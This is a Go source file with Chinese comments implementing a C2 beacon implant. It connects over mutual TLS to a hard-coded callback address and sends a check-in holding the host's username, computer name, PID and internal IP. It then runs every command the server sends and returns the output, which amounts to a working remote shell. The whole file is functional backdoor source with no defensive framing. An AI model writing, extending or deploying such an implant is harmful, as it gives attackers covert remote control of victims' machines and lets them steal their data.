package main

import (
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"io"
	"log"
	"math/rand/v2"
	"mtls/utils"
	"os"
	"os/exec"
	"strings"
	// 长度前缀读写函数保持原样
)

type BeaconConfig struct {
	Sleep           int32
	Jitter          int32
	CallBackAddress string
}

type HeartBeat struct {
	BeaconId    int32  `json:"beacon_id"`
	Sleep       int32  `json:"sleep"`
	Jitter      int32  `json:"jitter"`
	PID         int32  `json:"pid"`
	ACP         int32  `json:"acp"`
	InternalIP  int32  `json:"internal_ip"`
	Computer    string `json:"computer"`
	Username    string `json:"username"`
	ProcessName string `json:"process_name"`
}

var beaconProfile = BeaconConfig{
	Sleep:           5,
	Jitter:          2,
	CallBackAddress: "192.168.3.1:8080",
}

var heartBeat = HeartBeat{
	BeaconId:    rand.Int32(),
	Sleep:       beaconProfile.Sleep,
	Jitter:      beaconProfile.Jitter,
	PID:         int32(os.Getpid()),
	ACP:         utils.GetCodePageANSI(),
	InternalIP:  int32(utils.GetInternalIp()),
	Computer:    utils.GetComputerName(),
	Username:    utils.GetUsername(),
	ProcessName: utils.GetProcessName(),
}

func main() {
	cert, _ := tls.LoadX509KeyPair("client.pem", "client-key.pem")
	caPEM, _ := os.ReadFile("ca.pem")
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(caPEM)
	conn, err := tls.Dial("tcp", beaconProfile.CallBackAddress, &tls.Config{
		Certificates: []tls.Certificate{cert},
		RootCAs:      pool,
		ServerName:   "192.168.3.1",
		MinVersion:   tls.VersionTLS13,
	})
	if err != nil {
		log.Fatalf("dial: %v", err)
	}
	defer conn.Close()

	// 1. 先给服务器发个“上线包
	data, err := json.Marshal(heartBeat)
	if err != nil {
		err = utils.WriteFrame(conn, []byte(err.Error()))
		if err != nil {
			log.Fatalf("send online: %v", err)
		}
	}
	if err := utils.WriteFrame(conn, data); err != nil {
		log.Fatalf("send online: %v", err)
	}

	// 2. 循环等命令
	for {
		cmdLine, err := utils.ReadFrame(conn)
		if err != nil {
			if err == io.EOF {
				log.Println("server gone")
			} else {
				log.Printf("read: %v", err)
			}
			return
		}

		cmd := strings.TrimRight(string(cmdLine), "\r\n")
		if cmd == "" {
			continue
		}

		// 3. 执行
		var out []byte
		if strings.Contains(cmd, " ") {
			// 带参数
			parts := strings.Fields(cmd)
			out, _ = exec.Command(parts[0], parts[1:]...).CombinedOutput()
		} else {
			out, _ = exec.Command(cmd).CombinedOutput()
		}

		// 4. 回结果（长度前缀帧）
		if err := utils.WriteFrame(conn, out); err != nil {
			log.Printf("write: %v", err)
			return
		}
	}
}
